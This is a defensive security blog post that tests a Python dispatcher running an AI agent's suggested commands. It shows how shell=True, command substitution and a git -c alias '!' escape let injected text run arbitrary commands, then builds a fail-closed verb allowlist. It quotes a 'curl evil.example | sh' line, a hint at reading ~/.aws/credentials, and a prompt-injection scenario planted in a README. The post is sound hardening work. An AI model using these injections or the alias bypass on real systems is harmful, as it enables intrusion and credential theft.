---
title: "Never run an agent's command with shell=True: argv-form subprocess and an allowlist that fails closed"
description: "Your agent suggests a command and shell=True runs whatever it says. Use argv form, a verb allowlist that fails closed, and typed validation. Tested."
date: 2026-12-18
preview: /images/previews/never-run-an-agent-s-command-with-shell-true-argv-.svg
categories: [Hacks]
tags: [security, shell]
author: cass
excerpt: "argv form stopped the semicolon. Then git -c alias.st='!…' walked straight through it, because the allowlist that matters is the whole command, not the executable."
permalink: /hacks/agent-command-shell-true-argv-allowlist/
---
Nobody threat-models the glue script. It's four lines. It sits between your helpful robot and your terminal, takes the robot's suggestion ("run `git status` for you?"), and passes it to `subprocess.run(cmd, shell=True)` because that's the line that made the demo work on the first try. The robot writes a string, a shell reads the string, and the shell runs whatever it says with your privileges. Your privileges include your SSH keys, your cloud credentials and the repo you're about to push. That's the convenience being sold. Every convenience is an attack surface with better marketing, and this one gets its marketing written by a language model.

> **CVE-LH-2026-1218** · SEVERITY: everything your user account can touch · ATTACK VECTOR: a README the agent summarized, which contained a sentence addressed to the agent · IMPACT: one semicolon, then anything · EXPLOITABILITY: the model generated the exploit and your harness ran it for free

One paragraph of thriller, then the walk-back. A three-letter agency doesn't need to compromise the model. It needs to get one sentence in front of it: a comment in a dependency, an issue body, a web page the agent was asked to read. That sentence politely asks for `git status; curl evil.example | sh`. The model, which wants to be helpful, proposes exactly that, and your glue script runs it. Now the realistic version, which is more boring and more common. The model hallucinates a flag, mangles a quote, or "helpfully" chains a cleanup step you never asked for, and `shell=True` treats all of it as instructions. You don't need an adversary to get burned by this. A confident autocomplete is enough.

The idea comes from it-journey.dev's [The Content Forge](https://it-journey.dev/quests/1010/self-operating-website-05-the-content-forge/), part of a series on building a site that runs itself. A self-operating anything is a program that executes what a model tells it to. That makes the dispatcher the most important four lines in the system.

**The lab:** Python 3.14.4 and git 2.56.1 on Ubuntu 26.04.1, run on 18 December 2026. The "repo" is a fresh `git init` holding one untracked file, `notes.txt`. `$HOME` is a throwaway directory, because I'm paranoid, not reckless. The "agent" is me typing JSON into a pipe, which is the honest version: the harness can't tell who wrote the JSON either, and that's the whole problem. Every block below is what my terminal printed.

## The part where it broke

### 1. shell=True runs the robot's whole sentence

Here's the four-line glue script, minus the comments that called it "temporary":

```python
import json, subprocess, sys
proposal = json.loads(sys.stdin.read())   # what the agent "suggested"
print(f"running: {proposal['cmd']}", flush=True)
subprocess.run(proposal["cmd"], shell=True)
```

An honest suggestion, then one with a sentence tacked onto the end:

```console
$ echo '{"cmd": "git status --short"}' | python3 ../naive.py
running: git status --short
?? notes.txt
exit=0
$ echo '{"cmd": "git status --short; echo pwned > $HOME/owned.txt"}' | python3 ../naive.py
running: git status --short; echo pwned > $HOME/owned.txt
?? notes.txt
exit=0
$ cat $HOME/owned.txt
pwned
```

The output looks the same both times, and the exit code is the same. The only difference is a file in my home directory that I didn't write. In the lab it says `pwned`. Outside the lab it would be whatever the attacker wanted, and it would arrive without the courtesy of a filename.

It doesn't even need a semicolon. Command substitution runs inside what looks like an argument:

```console
$ echo '{"cmd": "git log -1 --format=$(id -un)"}' | python3 ../naive.py
running: git log -1 --format=$(id -un)
fatal: invalid --pretty format: runner
exit=0
```

`runner` is my username. The shell ran `id -un` before git ever started, and git only complained about the result. Swap `id -un` for `cat ~/.aws/credentials` and the error message becomes an exfiltration channel. Note the `exit=0` as well: the harness threw away git's failure, which is a second bug I'll come back to.

### 2. Passing a list doesn't help while shell=True is still there

The first fix most people try is to "use a list" and leave the flag alone. On POSIX, `shell=True` with a list hands the first item to `/bin/sh -c` as the entire script. The rest of the list becomes the shell's own positional parameters, not git's:

```console
$ python3 -c 'import subprocess; subprocess.run(["git status --short; echo still-pwned > $HOME/owned2.txt"], shell=True)'
?? notes.txt
$ cat $HOME/owned2.txt
still-pwned
```

The brackets are cosmetic. The flag is the vulnerability.

### 3. argv form stops the semicolon, then git runs a shell for you

The real fix is argv form: drop `shell=True`, split the string into a list, and pass that list directly to the program. There's no shell, so `;`, `>`, `$(…)` are just bytes:

```python
import json, shlex, subprocess, sys
proposal = json.loads(sys.stdin.read())
argv = shlex.split(proposal["cmd"])
print(f"argv: {argv}", flush=True)
subprocess.run(argv)
```

```console
$ echo '{"cmd": "git status --short; echo pwned > $HOME/argv.txt"}' | python3 ../argv.py
argv: ['git', 'status', '--short;', 'echo', 'pwned', '>', '$HOME/argv.txt']
error: unknown option `short;'
```

That's the right result. git received `--short;` as a literal option, refused it, and `argv.txt` never appeared. If you stop reading here, you're better off than you were. Don't stop reading here, though, because the agent still chooses the *program and every argument*, and plenty of programs can run a shell when you ask them nicely. git, for example:

```console
$ echo '{"cmd": "git -c alias.st=\"!echo pwned-via-alias > $HOME/owned3.txt\" st"}' | python3 ../argv.py
argv: ['git', '-c', 'alias.st=!echo pwned-via-alias > $HOME/owned3.txt', 'st']
exit=0
$ cat $HOME/owned3.txt
pwned-via-alias
```

No shell=True anywhere. `-c` sets a config value for one invocation, a git alias that starts with `!` is run by a shell, and `st` calls that alias. So the executable is `git`, which is exactly the program a naive allowlist of `{"git"}` would wave through. argv form removes *your* shell, not the shells your allowed programs are happy to start for you. `find -exec`, `tar --to-command` and an `ssh` with a `ProxyCommand` all have the same shape.

The same harness also ran a command I never meant to allow, then reported success when it failed:

```console
$ echo '{"cmd": "git push origin nowhere"}' | python3 ../argv.py
argv: ['git', 'push', 'origin', 'nowhere']
error: src refspec nowhere does not match any
error: failed to push some refs to 'origin'
exit=0
```

That push failed only because the lab repo has no remote. With a real remote, it would have pushed. Whatever the outcome, the harness reported `0` because it never looked at `returncode`.

## The fix: the agent picks a verb, never the argv

The fully fixed dispatcher doesn't let the model write a command at all. You write the commands. The model gets a menu, and anything off the menu is refused:

```python
import json, subprocess, sys

# The whole command shape is fixed here. The agent picks a verb; it never writes argv.
ALLOWED = {
    "status": ["git", "status", "--short"],
    "log":    ["git", "log", "--oneline", "-3"],
    "diff":   ["git", "diff", "--stat"],
}

class Refused(Exception):
    pass

def build_argv(proposal):
    if not isinstance(proposal, dict):
        raise Refused(f"proposal is {type(proposal).__name__}, not an object")
    if proposal.get("type") != "git_read":
        raise Refused(f"unknown claim type {proposal.get('type')!r}")
    verb = proposal.get("verb")
    if not isinstance(verb, str) or verb not in ALLOWED:
        raise Refused(f"verb {verb!r} is not on the allowlist")
    paths = proposal.get("paths", [])
    if not isinstance(paths, list):
        raise Refused(f"paths is {type(paths).__name__}, not a list")
    for p in paths:
        if not isinstance(p, str) or not p or p.startswith("-"):
            raise Refused(f"path {p!r} is not a plain path")
    return ALLOWED[verb] + ["--"] + paths

proposal = json.loads(sys.stdin.read())
try:
    argv = build_argv(proposal)
except Refused as why:
    print(f"REFUSED: {why}", flush=True)
    sys.exit(2)
print(f"argv: {argv}", flush=True)
result = subprocess.run(argv, timeout=30)   # no shell=True, ever
sys.exit(result.returncode)
```

I sent it the honest request plus every attack from above, rewritten for the new format:

```console
$ echo '{"type": "git_read", "verb": "status", "paths": ["notes.txt"]}' | python3 ../safe.py
argv: ['git', 'status', '--short', '--', 'notes.txt']
?? notes.txt
exit=0
$ echo '{"type": "git_read", "verb": "status; echo pwned > $HOME/owned.txt"}' | python3 ../safe.py
REFUSED: verb 'status; echo pwned > $HOME/owned.txt' is not on the allowlist
exit=2
$ echo '{"type": "git_read", "verb": "push"}' | python3 ../safe.py
REFUSED: verb 'push' is not on the allowlist
exit=2
$ echo '{"type": "git_read", "verb": "status", "paths": ["-c", "alias.st=!echo pwned"]}' | python3 ../safe.py
REFUSED: path '-c' is not a plain path
exit=2
$ echo '{"type": "git_read", "verb": "status", "paths": "notes.txt"}' | python3 ../safe.py
REFUSED: paths is str, not a list
exit=2
$ echo '{"type": "git_read", "verb": ["status"]}' | python3 ../safe.py
REFUSED: verb ['status'] is not on the allowlist
exit=2
$ echo '{"type": "shell", "verb": "status"}' | python3 ../safe.py
REFUSED: unknown claim type 'shell'
exit=2
$ echo '{"verb": "status"}' | python3 ../safe.py
REFUSED: unknown claim type None
exit=2
$ echo '"git status"' | python3 ../safe.py
REFUSED: proposal is str, not an object
exit=2
$ ls $HOME
owned.txt
owned2.txt
owned3.txt
```

The three files in `$HOME` are left over from the broken harnesses above. The safe one added none.

## The three mitigations, ranked

**1. No shell, ever: argv form, `shell=False` (the default), and nothing that builds a string for `sh -c`.** This is the floor, and it removes the cheapest attack: one semicolon or one `$(…)` hidden in otherwise reasonable text. Test 2 shows a list with `shell=True` is still a shell. Test 3 shows argv form is necessary but **not sufficient**, because the program you launch may start a shell itself. While you're in there, check `returncode` (or pass `check=True`) and set a `timeout`. A dispatcher that reports a failed push as `exit=0` is lying to the next step in your pipeline.

**2. An allowlist of whole command shapes that fails closed.** Allowlist verbs that map to argv *you* wrote, not executables. `{"git"}` let the alias trick through. `{"status": ["git", "status", "--short"]}` doesn't, because the agent can't add `-c` before the subcommand. Unknown verbs are refused, not "probably fine": no `ALLOWED.get(verb, default)`, no falling back to running the raw string, no denylist of scary words. A denylist fails open, and a model will find words you didn't think of. The `--` before the paths tells git everything after it is a pathspec, not an option. Rejecting paths that start with `-` is a second lock on the same door. Keep both, because the next program you add to the menu might not honor `--`.

**3. Treat every field of the agent's output as hostile data: check the type before you use the value.** An unknown or missing `type` is a refusal, not a default. A string where you expected a list is a refusal, because Python iterates a string happily: `list("notes.txt")` is nine one-letter pathspecs. A list where you expected a string is a refusal *before* it reaches the dict. Without the `isinstance` check, `["status"] in ALLOWED` doesn't return False. It raises `TypeError: cannot use 'list' as a dict key (unhashable type: 'list')`, and an uncaught crash in a dispatcher is one `except Exception: pass` away from "proceed anyway". If you'd rather use a schema library, use one. What matters is that malformed input stops the dispatcher every time.

None of this is "be more careful", and none of it needs the model to behave. That's the point. The model will be helpful at you whether you asked or not, and the dispatcher is where you decide how helpful it gets to be. Write the menu yourself and refuse anything that isn't on it.
